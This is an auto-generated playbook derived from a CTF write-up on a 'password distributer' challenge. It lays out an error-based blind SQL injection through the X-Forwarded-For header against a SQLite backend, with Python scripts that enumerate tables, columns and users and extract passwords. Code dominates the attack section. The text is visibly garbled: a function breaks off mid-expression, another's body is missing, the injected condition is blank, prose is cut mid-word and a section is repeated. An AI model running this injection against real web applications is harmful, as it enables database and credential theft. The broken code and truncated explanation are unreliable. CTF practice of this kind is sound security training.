# Possibly secure 2003 web app

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2FCBB98F096F7557`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/martina-ctf/web/possibly-secure-2003-webapp/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/martina-ctf/web/possibly-secure-2003-webapp/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Hey! I started working at a new company, and accidentally broke their password distributer. Can you figure out how to recover it?

## Concept

Reproduce the documented solution for Possibly secure 2003 web app and recover the flag.

## Objective

Reproduce the documented solution for Possibly secure 2003 web app and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/7 snippets parsed; none executed.

## Indicators

- Building the Oracle
- The Extraction Script
- Step 1: Enumerating Tables
- Step 2: Enumerating Columns

## Tools

python

## Phases

### analysis: Building the Oracle

Now I needed a way to reliably distinguish between TRUE and FALSE conditions. I couldn't just use boolean-based injection because I needed something that would cause an error only when a condition is true. The technique: SQLite has a quirk where LIKE 'a' ESCAPE '' causes an error (empty escape character). I could use this in a CASE statement: How this works: If is TRUE → executes 'a' LIKE 'a' ESCAPE '' → SQL error → shorter response (≤720 bytes) If is FALSE → returns 0 → no error → normal respon

Documented artifact:
X-Forwarded-For: 0'||(CASE WHEN  THEN ('a' LIKE 'a' ESCAPE '') ELSE 0 END)||'

**Expected:** returns 0 → no error → normal response (≈753 bytes) If I trigger the WAF → ban page (≈765 bytes) I tested this with a simple true condition and confirmed it worked.

### exfiltration: The Extraction Script

I wrote a Python script with two core functions: The beauty of this approach is that I could reuse the same script for everything—just by changing the SQL query passed to extract().

```python
import requests, string

URL = "http://{target_ip}/index.php"
TRUE_MAX = 720   # Response length threshold for TRUE condition

def probe(cond: str) -> bool:
    """Test if a SQL condition is true using error-based oracle"""
    payload = f"0'||(CASE WHEN {cond} THEN ('a' LIKE 'a' ESCAPE '') ELSE 0 END)||'"
    r = requests.post(URL,
        headers={"X-Forwarded-For": payload},
        data={"user": "a", "pass": "a"})
    return len(r.text) 0"):
            break
        # Brute force the character
        for ch in charset:
            if probe(f"unicode(substr(({sql}),{pos},1))={ord(ch)}"):
                out.append(ch)
                print(ch, end='', flush=True)  # Live progress
                break
    return "".join(out)
```

### enumeration: Step 1: Enumerating Tables

First, I needed to know what tables existed in the database. In SQLite, you query sqlite_master: Results: badlogin (aha! this is where banned IPs are stored) sqlite_sequence users (jackpot!)

```python
# Enumerate tables
for i in range(10):  # Try first 10 tables
    table = extract(f"SELECT name FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {i}")
    if table:
        print(f"Table {i}: {table}")
```

### enumeration: Step 2: Enumerating Columns

Now I knew there was a users table. What columns does it have? Results: id user pass Perfect! Exactly what I needed.

```python
# Enumerate columns in 'users' table
for i in range(10):
    col = extract(f"SELECT name FROM pragma_table_info('users') ORDER BY cid LIMIT 1 OFFSET {i}")
    if col:
        print(f"Column {i}: {col}")
```

### enumeration: Step 3: Enumerating Users

Time to see what users exist: Results: admin (ID=1) flag (ID=2) That second username got my attention immediately. A user literally named flag? That's almost certainly where the flag is!

```python
# Enumerate users
for i in range(10):
    username = extract(f"SELECT user FROM users ORDER BY id LIMIT 1 OFFSET {i}")
    if username:
        print(f"User {i}: {username}")
```

### exfiltration: Step 4: Extracting Passwords

First, I tried getting the admin password out of curiosity: Result: this will never match anyway I tried logging in with these credentials just to confirm—no luck. The password was probably hashed differently or it was a decoy. Now for the real prize—the flag user's password: As the script ran, character by character, I watched the flag materialize on my screen! Flag captured!

```python
admin_pass = extract("SELECT pass FROM users WHERE user='admin' LIMIT 1")
print(f"Admin password: ")
```

### exfiltration: Step 4: Extracting Passwords (command 2)

First, I tried getting the admin password out of curiosity: Result: this will never match anyway I tried logging in with these credentials just to confirm—no luck. The password was probably hashed differently or it was a decoy. Now for the real prize—the flag user's password: As the script ran, character by character, I watched the flag materialize on my screen! Flag captured!

```python
flag_pass = extract("SELECT pass FROM users WHERE user='flag' LIMIT 1")
print(f"Flag password: ")
```

### exploitation: Solution Script

Perform the documented Solution Script step.

```python
import requests, string

URL = "http://{target_ip}/index.php"
TRUE_MAX = 720

def probe(cond: str) -> bool:
    """Test if a SQL condition is true using error-based oracle"""
    payload = f"0'||(CASE WHEN {cond} THEN ('a' LIKE 'a' ESCAPE '') ELSE 0 END)||'"
    r = requests.post(URL,
        headers={"X-Forwarded-For": payload},
        data={"user": "a", "pass": "a"})
    return len(r.text) 0"):
            break
        for ch in charset:
            if probe(f"unicode(substr(({sql}),{pos},1))={ord(ch)}"):
                out.append(ch)
                print(ch, end='', flush=True)
                break
    return "".join(out)

# Enumerate tables
print("[+] Enumerating tables...")
for i in range(10):
    table = extract(f"SELECT name FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {i}")
    if table:
        print(f"\n[*] Table {i}: {table}")

# Enumerate columns in 'users' table
print("\n[+] Enumerating columns in 'users' table...")
for i in range(10):
    col = extract(f"SELECT name FROM pragma_table_info('users') ORDER BY cid LIMIT 1 OFFSET {i}")
    if col:
        print(f"\n[*] Column {i}: {col}")

# Enumerate users
print("\n[+] Enumerating users...")
for i in range(10):
    username = extract(f"SELECT user FROM users ORDER BY id LIMIT 1 OFFSET {i}")
    if username:
        print(f"\n[*] User {i}: {username}")

# Extract admin password (decoy)
print("\n[+] Extracting admin password...")
admin_pass = extract("SELECT pass FROM users WHERE user='admin' LIMIT 1")
print(f"\n[*] Admin password: ")

# Extract flag user password (the actual flag)
print("\n[+] Extracting flag password...")
flag_pass = extract("SELECT pass FROM users WHERE user='flag' LIMIT 1")
print(f"\n[*] Flag password: ")
print(f"\n[!] FLAG: {flag_pass}")
```

## Lessons Learned

- X-Forwarded-For, X-Real-IP, X-Originating-IP
- User-Agent, Referer
- Custom application headers

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/martina-ctf/web/possibly-secure-2003-webapp/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/martina-ctf/web/possibly-secure-2003-webapp/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
